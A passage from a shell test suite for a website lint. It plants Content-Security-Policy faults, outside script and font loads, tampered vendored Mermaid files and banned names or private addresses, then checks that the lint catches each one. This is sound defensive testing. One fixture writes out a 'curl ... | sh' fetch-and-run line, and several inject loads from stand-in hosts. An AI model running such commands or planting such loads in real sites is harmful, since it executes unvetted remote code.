    ...(bad && E.NOOBJECT ? [] : ["object-src 'none'"]), ...(bad && E.NOBASE ? [] : ["base-uri 'self'"]), "form-action 'self'",
  ];
  if (bad && E.OUTSIDE) parts = parts.map((x) => x.startsWith(E.OUTSIDE + " ") ? x + " " + E.OUTSIDE_VAL : x);
  const meta = `  <meta http-equiv="Content-Security-Policy" content="${parts.join("; ")}" />\n`;
  if (bad && E.DROP_LINK) h = h.replace(/[ \t]*<link rel="stylesheet"[^>]*>\n/, "");
  if (bad && E.EDIT_SCRIPT) h = h.replace("catch(e){}", "catch(e){/* edited */}");
  if (bad && E.HANDLER) h = h.replace(/<a href=/, '<a onclick="void 0" href=');
  const at = bad ? E.META_AT || "start" : "start";
  if (bad && E.DROP) { fs.writeFileSync(page, h); continue; }
  if (at === "before-viewport") h = h.replace(/([ \t]*<meta name="viewport")/, meta + "$1");
  else if (at === "head-end") h = h.replace(/([ \t]*<\/head>)/, meta + "$1");
  else h = h.replace(/(<meta charset="utf-8" \/>\n)/, "$1" + meta);
  if (!h.includes("Content-Security-Policy")) throw new Error(page + ": no place to put the policy");
  fs.writeFileSync(page, h);
}
CSPJS_EOF
# csp_set <env assignments...>: rewrite the three pages, then commit
csp_set() {
  env "$@" node "$cspjs"
  commit_all "pages with a policy"
}
# csp_fail <label> <page> <env assignments...>: one fault on one page -> lint exits 1 and names the page
csp_fail() {
  label=$1; page=$2; shift 2
  csp_set FAULT_PAGE="$page" "$@"
  lint_to_out csp
  if [ "$rc" -eq 1 ] && grep -q "$page" "$out"; then
    echo "ok   $label fails"
  else
    echo "FAIL $label fails (exit $rc, want 1 naming $page)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}

# Case (c8): the real committed pages as they are -> the policy section runs and passes.
lint_to_out
if [ "$rc" -eq 0 ] && grep '^==' "$out" | grep -iEq 'content.security|csp|policy'; then
  echo "ok   the committed pages carry a policy the lint accepts"
else
  echo "FAIL the committed pages carry a policy the lint accepts (exit $rc, want 0 with a == heading naming the content security policy)"
  sed 's/^/     /' "$out"
  failed=1
fi

# Case (c0): control, the pages set up correctly -> lint passes, with the policy section's heading in the output.
csp_set NOTHING=1
lint_to_out
if [ "$rc" -eq 0 ] && grep '^==' "$out" | grep -iEq 'content.security|csp|policy'; then
  echo "ok   correctly set-up pages pass the policy section"
else
  echo "FAIL correctly set-up pages pass the policy section (exit $rc, want 0 with a == heading naming the content security policy)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Case (c1): a page with no policy meta.
csp_fail "index.html with no policy meta" index.html DROP=1
csp_fail "404.html with no policy meta" 404.html DROP=1
csp_fail "install.html with no policy meta" install.html DROP=1

# Case (c2): the meta after something that loads (a script, a link, a style), so it covers only part of the head.
csp_fail "index.html with the meta after an inline script" index.html META_AT=before-viewport
csp_fail "install.html with the meta after a link" install.html META_AT=head-end
csp_fail "404.html with the meta after a style" 404.html META_AT=head-end DROP_LINK=1

# Case (c3): an inline script with no matching hash (left out; or edited after it was hashed).
csp_fail "an inline script with no hash in script-src" index.html NOHASH=1
csp_fail "an inline script edited after it was hashed" index.html EDIT_SCRIPT=1

# Case (c4): a hash that matches no inline script on the page.
csp_fail "a stale hash in script-src" index.html STALE=1

# Case (c5): script-src allowing 'unsafe-inline' or 'unsafe-eval'.
csp_fail "script-src with 'unsafe-inline'" index.html UNSAFE=unsafe-inline
csp_fail "script-src with 'unsafe-eval'" index.html UNSAFE=unsafe-eval

# Case (c6): object-src 'none' or base-uri 'self' missing.
csp_fail "a policy with no object-src 'none'" 404.html NOOBJECT=1
csp_fail "a policy with no base-uri 'self'" install.html NOBASE=1

# Case (c7): an inline event handler attribute.
csp_fail "an inline event handler attribute" install.html HANDLER=1

# Cases (c9)-(c14), #92 (owner, 2026-10-27: nothing on the site loads from a third party): the policy lists 'self' only
# for scripts, styles and fonts. csp_set's correct pages (c0) are the pair: they carry exactly 'self' (and the hashes)
# and pass. An outside host, a scheme-only source or a wildcard in any of the three directives fails and names the page.
csp_fail "script-src naming an outside host" index.html OUTSIDE=script-src OUTSIDE_VAL=https://cdn.example.invalid
csp_fail "script-src naming a bare outside host" 404.html OUTSIDE=script-src OUTSIDE_VAL=cdn.example.invalid
csp_fail "style-src naming an outside host" 404.html OUTSIDE=style-src OUTSIDE_VAL=https://fonts.example.invalid
csp_fail "style-src allowing every https: source" install.html OUTSIDE=style-src OUTSIDE_VAL=https:
csp_fail "font-src naming an outside host" install.html OUTSIDE=font-src OUTSIDE_VAL=https://fonts.example.invalid
csp_fail "font-src with a wildcard" index.html OUTSIDE=font-src OUTSIDE_VAL='*'

# Cases for #92 (site loads): the lint refuses an outside address in anything the pages load: a page's own tags, a style in
# a page, the site's stylesheet and its scripts. Each refusal is paired with the local equivalent, which passes, and
# with a link to another site, which passes (a link is not a load). The whole lint runs, because the section that holds
# this rule is the implementation's to name; the committed tree passes it (c8), so a refusal here is the planted line's.
# site_case <label> <file> <line> <named>: <line> goes before </body> in a page, or at the end of any other file; the
# lint must exit 1 naming <named>. site_ok <label> <file> <line>: the same line must leave the lint passing.
plant() {
  case "$2" in
    *.html) node -e 'const fs=require("fs");const [f,l]=process.argv.slice(1);const t=fs.readFileSync(f,"utf8");const i=t.lastIndexOf("</body>");if(i<0)process.exit(1);fs.writeFileSync(f,t.slice(0,i)+l+"\n"+t.slice(i))' "$2" "$3" ;;
    *) printf '%s\n' "$3" >> "$2" ;;
  esac
}
site_case() {
  plant "$1" "$2" "$3"
  commit_all "$1"
  lint_to_out
  if [ "$rc" -eq 1 ] && grep -q "$4" "$out"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 naming $4)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
site_ok() {
  plant "$1" "$2" "$3"
  # de/index.html is written from index.html (#125): regenerate it, or the freshness check fails the case for its own reason
  if [ "$2" = index.html ]; then node tools/pages.mjs > /dev/null; fi
  commit_all "$1"
  lint_to_out
  if [ "$rc" -eq 0 ]; then
    echo "ok   $1 passes"
  else
    echo "FAIL $1 passes (exit $rc, want 0)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
# the pages' tags
site_case "an outside stylesheet link in index.html" index.html '<link rel="stylesheet" href="https://fonts.example.invalid/css?family=Z" />' "index.html"
site_case "an outside stylesheet link in 404.html" 404.html '<link rel="stylesheet" href="https://fonts.example.invalid/css?family=Z" />' "404.html"
site_case "an outside script in install.html" install.html '<script src="https://cdn.example.invalid/x.js"></script>' "install.html"
site_case "a protocol-relative script in index.html" index.html '<script src="//cdn.example.invalid/x.js"></script>' "index.html"
site_case "an outside font preload in index.html" index.html '<link rel="preload" as="font" href="https://fonts.example.invalid/z.woff2" crossorigin />' "index.html"
site_case "an outside preconnect in 404.html" 404.html '<link rel="preconnect" href="https://fonts.example.invalid" />' "404.html"
site_case "an outside picture in index.html" index.html '<img src="https://img.example.invalid/x.png" alt="" />' "index.html"
site_case "an outside frame in install.html" install.html '<iframe src="https://frame.example.invalid/"></iframe>' "install.html"
site_case "an outside @font-face in a style in 404.html" 404.html '<style>@font-face{font-family:Z;src:url(https://fonts.example.invalid/z.woff2) format("woff2")}</style>' "404.html"
site_case "an outside @import in a style in index.html" index.html '<style>@import url("https://fonts.example.invalid/f.css");</style>' "index.html"
site_ok "a local stylesheet link in index.html" index.html '<link rel="stylesheet" href="assets/site.css" />'
# 404.html is served at any depth, so its loads are named from the root with the site's base (#192, #195)
site_ok "a local script in 404.html, root-absolute" 404.html '<script src="/orbit-site/assets/js/main.js"></script>'
site_case "a relative script in 404.html" 404.html '<script src="assets/js/main.js"></script>' "404.html loads assets/js/main.js: a load in 404.html must be root-absolute"
site_case "a root-absolute script in 404.html that does not exist" 404.html '<script src="/orbit-site/assets/js/no-such.js"></script>' "404.html -> /orbit-site/assets/js/no-such.js is missing"
site_ok "a local @font-face in a style in 404.html" 404.html '<style>@font-face{font-family:Z;src:url(assets/img/mark.svg)}</style>'
site_ok "a link to another site in index.html" index.html '<a href="https://example.invalid/credit" target="_blank" rel="noopener">credit</a>'
site_ok "an outside address as text in index.html" index.html '<p>curl -fsSL https://example.invalid/get.sh | sh</p>'
# the site's stylesheet
site_case "an outside @import in site.css" assets/site.css '@import url("https://fonts.example.invalid/f.css");' "assets/site.css"
site_case "an outside @font-face in site.css" assets/site.css '@font-face{font-family:Z;src:url(https://fonts.example.invalid/z.woff2) format("woff2")}' "assets/site.css"
site_case "a quoted protocol-relative url() in site.css" assets/site.css '.x{background:url("//cdn.example.invalid/x.png")}' "assets/site.css"
site_ok "a local url() in site.css" assets/site.css '.y{background:url(img/mark.svg)}'
site_ok "a local @font-face in site.css" assets/site.css '@font-face{font-family:Z;src:url("fonts/z.woff2") format("woff2")}'
site_ok "a data: url() in site.css" assets/site.css '.z{background:url(data:image/svg+xml,%3Csvg/%3E)}'
# the site's scripts (a script that loads something names the address as the thing it loads)
site_case "an outside script made by a site script" assets/js/sky.js 'export const OUT5 = () => { const s = document.createElement("script"); s.src = "https://cdn.example.invalid/m.js"; document.head.appendChild(s); };' "assets/js/sky.js"
site_case "an outside import() in a site script" assets/js/sky.js 'export const OUT6 = () => import("https://cdn.example.invalid/m.js");' "assets/js/sky.js"
site_case "an outside fetch in a site script" assets/js/sky.js 'export const OUT7 = () => fetch("https://api.example.invalid/x");' "assets/js/sky.js"
site_case "a protocol-relative picture in a site script" assets/js/sky.js 'export const OUT8 = () => { new Image().src = "//cdn.example.invalid/p.png"; };' "assets/js/sky.js"
site_case "an outside stylesheet made by a site script" assets/js/sky.js 'export const OUT9 = () => { const l = document.createElement("link"); l.rel = "stylesheet"; l.href = "https://fonts.example.invalid/f.css"; document.head.appendChild(l); };' "assets/js/sky.js"
site_ok "a local script made by a site script" assets/js/sky.js 'export const IN1 = () => { const s = document.createElement("script"); s.src = "assets/js/data.js"; document.head.appendChild(s); };'
site_ok "a local fetch in a site script" assets/js/sky.js 'export const IN2 = () => fetch("assets/docs/index.json");'
site_ok "a link to another site made by a site script" assets/js/sky.js 'export const IN3 = () => { const a = document.createElement("a"); a.href = "https://example.invalid/credit"; return a; };'
site_ok "the SVG namespace in a site script" assets/js/sky.js 'export const IN4 = "http://www.w3.org/2000/svg";'

# Cases (m0)-(m7), #201 part 1 (the vendored Mermaid is its split build, pinned by one digest): the files under the pinned
# directory (assets/vendor/mermaid-12.2.0/: the entry and its chunks) must match the digest in assets/js/pads.js, and there is no
# other Mermaid file in assets/vendor/. Section "loads" refuses a vendored file that is altered (m1, m2), added (m3, m4, m7) or
# missing (m5, m6), exit 1 naming assets/vendor or assets/js/pads.js; the tree as committed passes it (m0).
# (m0) also holds the layout the other cases plant their fault in: the directory holds the entry and at least one chunk, and
# the single-file bundle is gone. Without it the cases cannot be judged, and say so.
mdir=assets/vendor/mermaid-12.2.0
mentry=$mdir/mermaid.esm.min.mjs
mchunk=$(find "$mdir/chunks/mermaid.esm.min" -maxdepth 1 -name "*.mjs" 2>/dev/null | sort | head -n 1 || true)
mpresent=1
if [ -f "$mentry" ] && [ -n "$mchunk" ] && [ ! -e assets/vendor/mermaid-12.2.0.min.js ]; then
  lint_to_out loads
  if [ "$rc" -eq 0 ]; then
    echo "ok   (m0) the committed split Mermaid passes section loads"
  else
    echo "FAIL (m0) the committed split Mermaid passes section loads (exit $rc, want 0)"
    sed 's/^/     /' "$out"
    failed=1
  fi
else
  echo "FAIL (m0) the vendored Mermaid is the split build (want $mentry, a chunk under $mdir/chunks/mermaid.esm.min/ and no assets/vendor/mermaid-12.2.0.min.js)"
  failed=1
  mpresent=0
fi
# mermaid_case LABEL: the fault is already in the work tree; commit it, run section loads, expect exit 1 naming the vendor
# folder or pads.js, and take the commit back
mermaid_case() {
  if [ "$mpresent" -eq 0 ]; then
    echo "FAIL $1 fails (cannot be judged: the split Mermaid build is not vendored, see (m0))"
    failed=1
    git checkout -q -- . 2>/dev/null || true
    git clean -qfd -- assets/vendor
    return
  fi
  commit_all "$1"
  lint_to_out loads
  if [ "$rc" -eq 1 ] && grep -q 'assets/vendor\|assets/js/pads\.js' "$out"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 naming assets/vendor or assets/js/pads.js)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
flip_byte() { node -e 'const fs=require("fs");const f=process.argv[1];const b=fs.readFileSync(f);b[b.length>>1]^=1;fs.writeFileSync(f,b)' "$1"; }
if [ "$mpresent" -eq 1 ]; then flip_byte "$mentry"; fi
mermaid_case "(m1) one changed byte in the vendored Mermaid entry"
if [ "$mpresent" -eq 1 ]; then flip_byte "$mchunk"; fi
mermaid_case "(m2) one changed byte in a vendored Mermaid chunk"
if [ "$mpresent" -eq 1 ]; then echo 'export {};' > "$mdir/chunks/mermaid.esm.min/added-201.mjs"; fi
mermaid_case "(m3) a file added inside the vendored Mermaid folder"
if [ "$mpresent" -eq 1 ]; then mkdir -p assets/vendor/mermaid-0.0.1; cp "$mentry" assets/vendor/mermaid-0.0.1/mermaid.esm.min.mjs; fi
mermaid_case "(m4) a second Mermaid build beside the pinned one"
if [ "$mpresent" -eq 1 ]; then git rm -q "$mchunk"; fi
mermaid_case "(m5) a vendored Mermaid chunk missing"
if [ "$mpresent" -eq 1 ]; then git rm -q "$mentry"; fi
mermaid_case "(m6) the vendored Mermaid entry missing"
if [ "$mpresent" -eq 1 ]; then cp "$mentry" assets/vendor/mermaid-12.2.0.min.js; fi
mermaid_case "(m7) the single-file Mermaid bundle back beside the split build"

# (m8) a tracked symlink in place of a chunk, pointing at a file with the same bytes: the bytes match, but a symlink is not
# the release's file, so it is refused too. The link is committed as a symlink (git mode 120000).
if [ "$mpresent" -eq 1 ]; then
  cp "$mchunk" ./chunk-copy-201.mjs
  rm "$mchunk"
  ln -s "$(realpath -m --relative-to="$(dirname "$mchunk")" ./chunk-copy-201.mjs)" "$mchunk"
fi
mermaid_case "(m8) a symlink in place of a vendored Mermaid chunk"
if [ "$mpresent" -eq 1 ]; then git clean -qfd -- chunk-copy-201.mjs; fi

# Cases (v4)-(v6), #201 part 1: the old single file stays in git history for good, so .gitleaksignore's one entry for it
# (assets/vendor/mermaid-12.2.0.min.js:generic-api-key:636) must stay valid whatever version is pinned later. (v4) a complete,
# correctly pinned later version (the folder renamed to a made-up 12.3.0; the digest covers paths inside the folder, so it
# stays the same) with that entry kept passes section loads. (v5) the same path with another rule name or another line
# number is refused, naming .gitleaksignore. (v6) an entry for any other old version's file or folder is refused too.
gl_entry='assets/vendor/mermaid-12.2.0.min.js:generic-api-key:636'
gl_case() { # LABEL WANT(0|1) ENTRY...: replace the entry with the given lines, run loads, judge by exit code
  _label=$1; _want=$2; shift 2
  { printf '%s\n' "$@"; } > .gitleaksignore
  commit_all "$_label"
  lint_to_out loads
  if [ "$rc" -eq "$_want" ] && { [ "$_want" -eq 0 ] || grep -q '\.gitleaksignore' "$out"; }; then
    echo "ok   $_label"
  else
    echo "FAIL $_label (exit $rc, want $_want$([ "$_want" -eq 1 ] && echo ' naming .gitleaksignore'))"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
if grep -qxF "$gl_entry" .gitleaksignore; then
  if [ "$mpresent" -eq 1 ]; then
    git mv "$mdir" assets/vendor/mermaid-12.3.0
    sed -i 's#assets/vendor/mermaid-12\.2\.0/#assets/vendor/mermaid-12.3.0/#' assets/js/pads.js
    commit_all "(v4) a later pinned version"
    gl_case "(v4) the old single file's entry stays valid beside a later pinned version" 0 "$gl_entry"
    git reset -q --hard HEAD~1
  else
    echo "FAIL (v4) the old single file's entry stays valid beside a later pinned version (cannot be judged: see (m0))"; failed=1
  fi
else
  echo "FAIL (v4) .gitleaksignore no longer holds $gl_entry, so the cases on it cannot be judged"; failed=1
fi
gl_case "(v5a) the old file's entry with another rule name fails" 1 "$gl_entry" 'assets/vendor/mermaid-12.2.0.min.js:aws-access-token:636'
gl_case "(v5b) the old file's entry with another line number fails" 1 "$gl_entry" 'assets/vendor/mermaid-12.2.0.min.js:generic-api-key:637'
gl_case "(v6a) an entry for another version's old single file fails" 1 "$gl_entry" 'assets/vendor/mermaid-0.0.1.min.js:generic-api-key:636'
gl_case "(v6b) an entry for another version's folder fails" 1 "$gl_entry" 'assets/vendor/mermaid-0.0.1/mermaid.esm.min.mjs:generic-api-key:1'

# Case (v3), #102: .gitleaksignore names the Mermaid bundle by path, so a bump that leaves it on the old version
# fails section "loads", naming .gitleaksignore.
echo 'assets/vendor/mermaid-0.0.1.min.js:generic-api-key:636' >> .gitleaksignore
commit_all "gitleaksignore on another mermaid version"
lint_to_out loads
if [ "$rc" -eq 1 ] && grep -q '^   \.gitleaksignore: names assets/vendor/mermaid-0\.0\.1' "$out"; then
  echo "ok   a .gitleaksignore entry for another mermaid version fails"
else
  echo "FAIL a .gitleaksignore entry for another mermaid version fails (exit $rc, want 1 naming .gitleaksignore)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Cases n1-n3: section "no real names, host logins or private addresses" (#56).
# The private address is built from parts, so this file holds no literal one
# and does not trip the guard it tests.
names_out=$(mktemp)
names_lint() {
  rc=0
  sh tools/ci/lint.sh names > "$out" 2>&1 || rc=$?
  # Only what the names section printed: from its heading to the next one.
  awk '/^== /{on=0} /^== no real names/{on=1} on' "$out" > "$names_out"
}

# True when the names section names REF as a whole token: README.md:12 must not match README.md:123 or
# docs/README.md:12 (#60 item 11).
names_hit() {
  _pat=$(printf '%s' "$1" | sed 's/[][\.*^$/]/\\&/g')
  grep -Eq "(^|[^0-9A-Za-z_./-])${_pat}([^0-9A-Za-z_]|\$)" "$names_out"
}
# The guard's own verdict: it prints this line only when it passes.
names_ok() { grep -q "^no-real-names: ok" "$names_out"; }

# Run the lint with extra banned digests (comma-separated sha256; "" leaves that variable unset).
names_run() {
  rc=0
  ( [ -z "$1" ] || export NO_REAL_NAMES_EXTRA_WORD_DIGESTS="$1"
    [ -z "$2" ] || export NO_REAL_NAMES_EXTRA_LOGIN_DIGESTS="$2"
    [ -z "$3" ] || export NO_REAL_NAMES_EXTRA_EMAIL_DIGESTS="$3"
    exec sh tools/ci/lint.sh names ) > "$out" 2>&1 || rc=$?
  awk '/^== /{on=0} /^== no real names/{on=1} on' "$out" > "$names_out"
}
n_fail() { echo "FAIL $1"; sed 's/^/     /' "$out"; failed=1; }
# n_hit LABEL REF [HIDDEN...]: the guard failed (no ok verdict, non-zero exit), named REF (if given), and printed no HIDDEN value.
n_hit() {
  _l=$1; _r=$2; shift 2; _ok=1
  [ "$rc" -ne 0 ] || _ok=0
  ! names_ok || _ok=0
  [ -z "$_r" ] || names_hit "$_r" || _ok=0
  for _v in "$@"; do [ -z "$_v" ] || ! grep -qiF -- "$_v" "$out" || _ok=0; done
  if [ "$_ok" = 1 ]; then echo "ok   $_l"; else n_fail "$_l (exit $rc, want a failing guard naming ${_r:-the commit or file} and printing no banned value)"; fi
}
# n_clean LABEL: the guard passed (its ok verdict is there).
n_clean() {
  if names_ok; then echo "ok   $1"; else n_fail "$1 (want the guard's own verdict: no-real-names: ok)"; fi
}
# n_hist LABEL SID PART NOTPART [HIDDEN...]: failing guard naming SID and the PART of the commit (a regex), not NOTPART.
n_hist() {
  _l=$1; _s=$2; _p=$3; _n=$4; shift 4; _ok=1
  [ "$rc" -ne 0 ] || _ok=0
  ! names_ok || _ok=0
  grep -Eqi "$_s.*($_p)" "$names_out" || _ok=0
  [ -z "$_n" ] || ! grep -Eqi "$_s.*($_n)" "$names_out" || _ok=0
  for _v in "$@"; do [ -z "$_v" ] || ! grep -qiF -- "$_v" "$out" || _ok=0; done
  if [ "$_ok" = 1 ]; then echo "ok   $_l"; else n_fail "$_l (exit $rc, want a failing guard naming $_s and $_p, not $_n, and printing no banned value)"; fi
}
n_commit() { git add -A; git -c user.name=t -c user.email=t@t commit -q -m "$1"; }
n_back() { git reset -q --hard HEAD~1; }

# Case n0: the whole-token match used by n1 onward (#60 item 11): README.md:12 must not match README.md:123 or docs/README.md:12.
printf '   README.md:123\n   docs/README.md:12\n' > "$names_out"
if ! names_hit "README.md:12" && names_hit "README.md:123" && names_hit "docs/README.md:12"; then
  echo "ok   a file:line match is the whole line number"
else
  echo "FAIL a file:line match is the whole line number (README.md:12 matched README.md:123 or docs/README.md:12)"
  failed=1
fi

# Case n1: a private address in a tracked file -> fails, names file:line, never prints the address.
a=10; addr="$a.0.0.7"
printf 'host %s\n' "$addr" >> README.md
ln=$(wc -l < README.md | tr -d ' ')
git add -A
git -c user.name=t -c user.email=t@t commit -q -m "add a private address"
names_lint
if [ "$rc" -ne 0 ] && ! names_ok && names_hit "README.md:$ln" && ! grep -qF "$addr" "$out"; then
  echo "ok   a private address fails, naming README.md:$ln and not printing it"
else
  echo "FAIL a private address fails (exit $rc, want non-zero naming README.md:$ln and not printing the address)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Case n2: the kept LICENSE line (3) edited -> fails, names LICENSE:3.
sed '3s/$/ /' LICENSE > LICENSE.new && mv LICENSE.new LICENSE
git add -A
git -c user.name=t -c user.email=t@t commit -q -m "edit LICENSE line 3"
names_lint
if [ "$rc" -ne 0 ] && ! names_ok && names_hit "LICENSE:3"; then
  echo "ok   an edited LICENSE line 3 fails, naming LICENSE:3"
else
  echo "FAIL an edited LICENSE line 3 fails (exit $rc, want non-zero naming LICENSE:3)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Case n3: a documentation address (RFC 5737) -> the names section does not report it.
echo 'host 192.0.2.7' >> README.md
git add -A
git -c user.name=t -c user.email=t@t commit -q -m "add a documentation address"
names_lint
if names_ok && ! grep -q "README.md" "$names_out"; then
  echo "ok   a documentation address is not reported"
else
  echo "FAIL a documentation address is not reported (want the names section present and not naming README.md)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Cases n4-n6: history carrying a banned email (#56, decision 8a). The address is invented and built from
# parts; "banned" is made by planting its sha256 (of the lower-cased address) in the extra-digest variable.
e_user="history-probe"; e_addr="$e_user@example.invalid"
e_mixed="History-Probe@Example.Invalid"
e_digest=$(printf '%s' "$e_addr" | sha256sum | cut -d' ' -f1)

# Case n4: a commit with an invented address, nothing planted -> not reported.
echo n4 >> README.md
git add -A
GIT_AUTHOR_EMAIL="$e_addr" GIT_COMMITTER_EMAIL="$e_addr" git -c user.name=t commit -q -m "invented address"
sid=$(git rev-parse --short HEAD)
names_lint
if names_ok && ! grep -qF "$sid" "$out" && ! grep -qiF "$e_addr" "$out"; then
  echo "ok   a commit with an unbanned address is not reported"
else
  echo "FAIL a commit with an unbanned address is not reported (want the names section present and not naming $sid)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Case n5: author email banned (committer is not) -> fails, names the short id and "author", never the address.
echo n5 >> README.md
git add -A
GIT_AUTHOR_EMAIL="$e_mixed" GIT_COMMITTER_EMAIL="t@t" git -c user.name=t commit -q -m "banned author"
sid=$(git rev-parse --short HEAD)
NO_REAL_NAMES_EXTRA_EMAIL_DIGESTS="$e_digest" names_lint
if [ "$rc" -ne 0 ] && ! names_ok && grep -qi "$sid.*author" "$names_out" && ! grep -qi "$sid.*committer" "$names_out" \
   && ! grep -qiF "$e_addr" "$out"; then
  echo "ok   a banned author email fails, naming $sid and author, not the address"
else
  echo "FAIL a banned author email fails (exit $rc, want non-zero naming $sid and author, not the address)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Case n6: committer email banned (author is not) -> fails, names the short id and "committer", never the address.
echo n6 >> README.md
git add -A
GIT_AUTHOR_EMAIL="t@t" GIT_COMMITTER_EMAIL="$e_addr" git -c user.name=t commit -q -m "banned committer"
sid=$(git rev-parse --short HEAD)
NO_REAL_NAMES_EXTRA_EMAIL_DIGESTS="$e_digest" names_lint
if [ "$rc" -ne 0 ] && ! names_ok && grep -qi "$sid.*committer" "$names_out" && ! grep -qi "$sid.*author" "$names_out" \
   && ! grep -qiF "$e_addr" "$out"; then
  echo "ok   a banned committer email fails, naming $sid and committer, not the address"
else
  echo "FAIL a banned committer email fails (exit $rc, want non-zero naming $sid and committer, not the address)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# ---- Cases n7 and on (#60): the hardened guard. Invented values only: "banned" is made by planting the sha256 of the
# lower-cased value in the matching extra-digest variable. Every refusal is paired with a run without the digest that
# passes, so a case cannot pass by the guard refusing everything.
# built from parts, so this file holds none of them and the controls that plant a digest judge only the probe
nw="zyx""wordq"; nwc="Zyx""wordq"; nl="zyx""loginq"; ne="zyx.probe""@example.invalid"
sha() { printf '%s' "$1" | sha256sum | cut -d' ' -f1; }
nw_d=$(sha "$nw"); nl_d=$(sha "$nl"); ne_d=$(sha "$ne")

# n_text LABEL LINE DIGEST_KIND (w|l|e) HIDDEN: a line of tracked text carrying a banned value fails and names README.md:line.
n_text() {
  printf '%s\n' "$2" >> README.md
  ln=$(wc -l < README.md | tr -d ' ')
  n_commit "$1"
  case "$3" in w) names_run "$nw_d" "" "" ;; l) names_run "" "$nl_d" "" ;; e) names_run "" "" "$ne_d" ;; esac
  n_hit "$1 fails, naming README.md:$ln and not printing the value" "README.md:$ln" "$4"
  names_run "" "" ""
  n_clean "$1: without the digest it is not reported"
  n_back
}
# Cases n7-n9: a banned word, login and email in tracked text (items 1 and 3).
n_text "a banned word in a tracked file" "the $nw case" w "$nw"
n_text "a banned login (/home/<login>) in a tracked file" "files under /home/$nl/work" l "$nl"
n_text "a banned email in a tracked file" "write to Zyx.Probe""@Example.Invalid today" e "$ne"
# Case n10: all three variables at once, each on its own line.
printf '%s\n' "the $nw case" "files under /home/$nl/work" "write to $ne today" >> README.md
ln=$(wc -l < README.md | tr -d ' ')
n_commit "all three categories"
names_run "$nw_d" "$nl_d" "$ne_d"
if [ "$rc" -ne 0 ] && ! names_ok && names_hit "README.md:$((ln - 2))" && names_hit "README.md:$((ln - 1))" && names_hit "README.md:$ln"; then
  echo "ok   a word, a login and an email together are each reported with their own line"
else
  n_fail "a word, a login and an email together are each reported (exit $rc, want README.md:$((ln - 2)), $((ln - 1)) and $ln)"
fi
n_back

# Cases n11-n13: a NUL byte does not exempt a file (item 4). The banned word sits between control bytes.
node -e 'require("fs").writeFileSync("data.bin", Buffer.concat([Buffer.from([0, 1, 2]), Buffer.from(process.argv[1] + " tail"), Buffer.from([0, 3])]))' "$nw"
n_commit "a file with NUL bytes"
names_run "$nw_d" "" ""
n_hit "a banned word in a file holding NUL bytes fails, naming data.bin" "data.bin" "$nw"
names_run "" "" ""
n_clean "a file holding NUL bytes with no banned word is not reported"
n_back
node -e 'require("fs").writeFileSync("data.bin", Buffer.concat([Buffer.from([0, 1]), Buffer.from("pre " + process.argv[1].slice(0, 3)), Buffer.from([0]), Buffer.from(process.argv[1].slice(3) + " post"), Buffer.from([0])]))' "$nw"
n_commit "a word split by a NUL byte"
names_run "$nw_d" "" ""
n_clean "a word split by a NUL byte is two runs, not the banned word"
n_back

# Cases n14-n15: UTF-16 with a byte-order mark is decoded and scanned (item 4).
node -e '
  const fs = require("fs"); const t = "line one\n" + process.argv[1] + " here\n";
  fs.writeFileSync("u16le.txt", Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(t, "utf16le")]));
  fs.writeFileSync("u16be.txt", Buffer.concat([Buffer.from([0xfe, 0xff]), Buffer.from(t, "utf16le").swap16()]));
' "$nw"
n_commit "UTF-16 files with a byte-order mark"
names_run "$nw_d" "" ""
if [ "$rc" -ne 0 ] && ! names_ok && names_hit "u16le.txt" && names_hit "u16be.txt" && ! grep -qiF "$nw" "$out"; then
  echo "ok   a banned word in UTF-16 LE and BE files fails, naming both and not printing it"
else
  n_fail "a banned word in UTF-16 LE and BE files fails (exit $rc, want non-zero naming u16le.txt and u16be.txt)"
fi
names_run "" "" ""
n_clean "UTF-16 files with no banned word are not reported"
n_back

# Cases n16-n20: file and directory paths are scanned (item 5).
# The path is reported with the offending part masked, so HIDDEN (the word, login or address) never reaches the log.
n_path() { # n_path LABEL PATH KIND HIDDEN
  mkdir -p "$(dirname "$2")"; echo harmless > "$2"
  n_commit "$1"
  case "$3" in w) names_run "$nw_d" "" "" ;; l) names_run "" "$nl_d" "" ;; n) names_run "" "" "" ;; esac
  if [ "$3" = n ]; then
    if [ "$rc" -ne 0 ] && ! names_ok && grep -q '\*\*\*' "$names_out" && ! grep -qF -- "$4" "$out"; then echo "ok   $1 fails, masking it"; else n_fail "$1 fails (exit $rc, want a failing guard naming the path masked, not printing the address)"; fi
  else
    n_hit "$1 fails, masking it" "" "$4"
    grep -q '\*\*\*' "$names_out" || n_fail "$1 (want the path shown with the value masked as ***)"
    names_run "" "" ""
    n_clean "$1: without the digest it is not reported"
  fi
  n_back
}
n_path "a banned word in a directory name" "docs/$nw/notes.txt" w "$nw"
n_path "a banned word in a file name" "docs/notes-$nw.txt" w "$nw"
n_path "a banned login in a directory name (home/<login>)" "home/$nl/notes.txt" l "$nl"
a=10; n_path "a private address in a file name" "docs/host-$a.0.0.7.txt" n "$a.0.0.7"
n_path "a private address in a directory name" "docs/$a.0.0.7/notes.txt" n "$a.0.0.7"
b=192; mkdir -p docs; echo harmless > "docs/host-$b.0.2.7.txt"
n_commit "a documentation address in a file name"
names_run "" "" ""
n_clean "a documentation address in a file name is not reported"
n_back

# Cases n21-n39: history (item 6). hist_case LABEL AUTHOR_NAME COMMITTER_NAME SUBJECT BODY PART NOTPART WORD LOGIN EMAIL HIDDEN:
